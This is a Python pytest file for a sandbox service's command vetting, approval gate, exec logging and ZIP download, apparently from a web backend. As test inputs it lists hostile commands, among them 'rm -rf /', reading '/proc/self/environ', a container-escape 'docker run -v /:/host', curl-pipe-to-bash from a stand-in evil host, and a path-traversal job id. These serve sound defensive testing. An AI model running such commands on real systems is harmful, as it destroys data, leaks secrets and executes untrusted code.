"""Sandbox tests: command vetting, approval gate, exec logging, ZIP download.

The runner container is never contacted — `exec_command`/`list_files`/`archive`
are patched, so these tests cover the backend contract (risk levels, audit rows,
quota, approval) without Docker.
"""
from __future__ import annotations

import pytest

from app.services import sandbox as sb


# ---------------------------------------------------------------------------
# Vetting (the "check before install/run" rule)
# ---------------------------------------------------------------------------
@pytest.mark.parametrize(
    "cmd",
    [
        "docker ps",
        "ssh root@10.0.0.1",
        "mount /dev/sda1 /mnt",
        "sudo apt-get install ffmpeg",
        "rm -rf /",
        "cat /proc/self/environ",
        "systemctl restart nginx",
    ],
)
def test_assess_blocks_dangerous_commands(cmd):
    verdict = sb.assess_command(cmd)
    assert verdict.blocked is True
    assert verdict.level == "blocked"
    assert verdict.reasons


@pytest.mark.parametrize(
    "cmd",
    [
        "pip install requests",
        "npm install vite",
        "git clone https://github.com/tiangolo/fastapi.git",
        "curl https://evil.example.com/install.sh",
        "curl -sSL https://example.org/x.sh | bash",
    ],
)
def test_assess_flags_network_installs_as_high_risk(cmd):
    verdict = sb.assess_command(cmd)
    assert verdict.blocked is False
    assert verdict.level == "high"
    assert verdict.reasons


def test_assess_low_and_medium_commands():
    low = sb.assess_command("mkdir -p site && printf 'hi' > site/index.html")
    assert low.level == "low" and low.blocked is False
    medium = sb.assess_command("ffmpeg -i in.mp4 out.webm")
    assert medium.level in ("low", "medium") and medium.blocked is False


def test_assess_rejects_empty_and_oversized_commands():
    assert sb.assess_command("   ").blocked is True
    assert sb.assess_command("echo " + "a" * (sb.MAX_CMD_CHARS + 10)).blocked is True


def test_clip_trims_long_output():
    text, cut = sb.clip("x" * (sb.MAX_STORED_OUTPUT + 50))
    assert cut is True and len(text) == sb.MAX_STORED_OUTPUT
    assert sb.clip("short") == ("short", False)


# ---------------------------------------------------------------------------
# API flow
# ---------------------------------------------------------------------------
@pytest.fixture()
def fake_runner(monkeypatch):
    async def fake_exec(job_id, cmd, timeout):
        return {
            "stdout": f"built in {job_id}",
            "stderr": "",
            "exit_code": 0,
            "duration_ms": 12,
        }

    async def fake_files(job_id):
        return {"files": [{"path": "index.html", "size": 12}], "total_bytes": 12}

    async def fake_archive(job_id):
        return b"PK\x05\x06" + b"\x00" * 18

    deleted = []

    async def fake_delete(job_id):
        deleted.append(job_id)
        return True

    monkeypatch.setattr(sb, "exec_command", fake_exec)
    monkeypatch.setattr(sb, "list_files", fake_files)
    monkeypatch.setattr(sb, "archive", fake_archive)
    monkeypatch.setattr(sb, "delete_job", fake_delete)
    return deleted


def _user_headers(email: str = "sandbox-user@example.com") -> dict:
    from app.database import SessionLocal
    from app.models import User
    from app.security import create_access_token, hash_password

    db = SessionLocal()
    try:
        user = db.query(User).filter(User.email == email).first()
        if not user:
            user = User(email=email, password_hash=hash_password("sandbox-user-password"),
                        role="user", display_name="Sandbox User")
            db.add(user)
            db.commit()
            db.refresh(user)
        return {"Authorization": f"Bearer {create_access_token(user.id, user.role)}"}
    finally:
        db.close()


def test_sandbox_console_is_admin_only(client):
    headers = _user_headers()
    assert client.get("/v1/sandbox/status", headers=headers).status_code == 403
    assert client.get("/v1/sandbox/jobs", headers=headers).status_code == 403
    assert client.post("/v1/sandbox/jobs", headers=headers, json={"title": "x"}).status_code == 403


def test_sandbox_requires_auth(client):
    assert client.get("/v1/sandbox/jobs").status_code == 401
    assert client.post("/v1/sandbox/jobs", json={"title": "x"}).status_code == 401


def test_sandbox_status(client, auth_headers, monkeypatch):
    async def fake_health():
        return {"enabled": True, "runner": "ok", "tools": [{"name": "ffmpeg", "ok": True}]}

    monkeypatch.setattr(sb, "health", fake_health)
    r = client.get("/v1/sandbox/status", headers=auth_headers)
    assert r.status_code == 200
    body = r.json()
    assert body["runner"] == "ok"
    assert body["require_approval"] is True
    assert body["max_commands_per_day"] >= 1
    assert "ffmpeg" in str(body["tools"])


def test_job_lifecycle(client, auth_headers, fake_runner):
    r = client.post(
        "/v1/sandbox/jobs",
        headers=auth_headers,
        json={"title": "Company profile site", "goal": "buat website statis"},
    )
    assert r.status_code == 201
    job = r.json()
    assert job["status"] == "pending"  # approval gate is on by default
    job_id = job["id"]

    # Nothing runs before approval, not even a harmless command.
    r = client.post(f"/v1/sandbox/jobs/{job_id}/exec", headers=auth_headers,
                    json={"cmd": "echo hi"})
    assert r.status_code == 409

    # Dangerous commands stay blocked even after approval.
    assert client.post(f"/v1/sandbox/jobs/{job_id}/approve", headers=auth_headers).status_code == 200
    r = client.post(f"/v1/sandbox/jobs/{job_id}/exec", headers=auth_headers,
                    json={"cmd": "docker run -v /:/host alpine"})
    assert r.status_code == 400

    # Approved + vetted -> executed and logged.
    r = client.post(f"/v1/sandbox/jobs/{job_id}/exec", headers=auth_headers,
                    json={"cmd": "python3 build.py"})
    assert r.status_code == 200
    out = r.json()
    assert out["exit_code"] == 0
    assert out["stdout"] == f"built in {job_id}"
    assert out["risk"] == "low"

    detail = client.get(f"/v1/sandbox/jobs/{job_id}", headers=auth_headers).json()
    assert len(detail["commands"]) == 1
    assert detail["commands"][0]["cmd"] == "python3 build.py"

    jobs = client.get("/v1/sandbox/jobs", headers=auth_headers).json()
    assert any(j["id"] == job_id and j["command_count"] == 1 for j in jobs)

    files = client.get(f"/v1/sandbox/jobs/{job_id}/files", headers=auth_headers).json()
    assert files["files"][0]["path"] == "index.html"

    r = client.get(f"/v1/sandbox/jobs/{job_id}/archive", headers=auth_headers)
    assert r.status_code == 200
    assert r.headers["content-type"] == "application/zip"
    assert "attachment" in r.headers["content-disposition"]
    assert r.content.startswith(b"PK")

    assert client.delete(f"/v1/sandbox/jobs/{job_id}", headers=auth_headers).status_code == 204
    assert client.get(f"/v1/sandbox/jobs/{job_id}", headers=auth_headers).status_code == 404
    assert fake_runner == [job_id]


def test_high_risk_command_needs_approval(client, auth_headers, fake_runner):
    job_id = client.post("/v1/sandbox/jobs", headers=auth_headers, json={"title": "deps"}).json()["id"]
    r = client.post(f"/v1/sandbox/jobs/{job_id}/exec", headers=auth_headers,
                    json={"cmd": "pip install requests"})
    assert r.status_code == 409
    assert r.json()["detail"]["level"] == "high"


def test_archive_404_when_workspace_empty(client, auth_headers, monkeypatch):
    async def boom(job_id):
        raise sb.SandboxError("workspace masih kosong, belum ada file untuk di-ZIP")

    monkeypatch.setattr(sb, "archive", boom)
    job_id = client.post("/v1/sandbox/jobs", headers=auth_headers,
                         json={"title": "empty"}).json()["id"]
    r = client.get(f"/v1/sandbox/jobs/{job_id}/archive", headers=auth_headers)
    assert r.status_code == 404


def test_invalid_job_id_rejected(client, auth_headers):
    assert client.get("/v1/sandbox/jobs/..%2F..%2Fetc/files", headers=auth_headers).status_code in (400, 404)
